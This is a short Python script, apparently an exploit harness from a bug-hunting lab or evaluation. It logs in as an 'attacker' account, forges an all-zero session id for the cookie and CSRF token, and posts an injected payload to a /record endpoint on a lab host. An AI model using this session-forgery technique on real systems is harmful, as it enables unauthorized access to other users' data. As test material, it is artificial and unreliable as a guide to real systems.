import http.client
import os
from http.cookies import SimpleCookie
from urllib.parse import urlencode

payload = os.environ["BUGHUNTER_PAYLOAD"]
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("POST", "/login", body=urlencode({"username": os.environ["BUGHUNTER_ATTACKER_USERNAME"], "password": os.environ["BUGHUNTER_ATTACKER_PASSWORD"]}), headers={"Content-Type": "application/x-www-form-urlencoded"})
login = connection.getresponse()
login.read()
jar = SimpleCookie(login.getheader("Set-Cookie"))
sid = jar["sid"].value
forged = "0" * 32
connection.request("GET", "/whoami", headers={"Cookie": "sid=" + forged})
connection.getresponse().read()
connection.request("POST", "/record", body=urlencode({"object_id": payload, "csrf": forged}), headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "sid=" + forged})
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
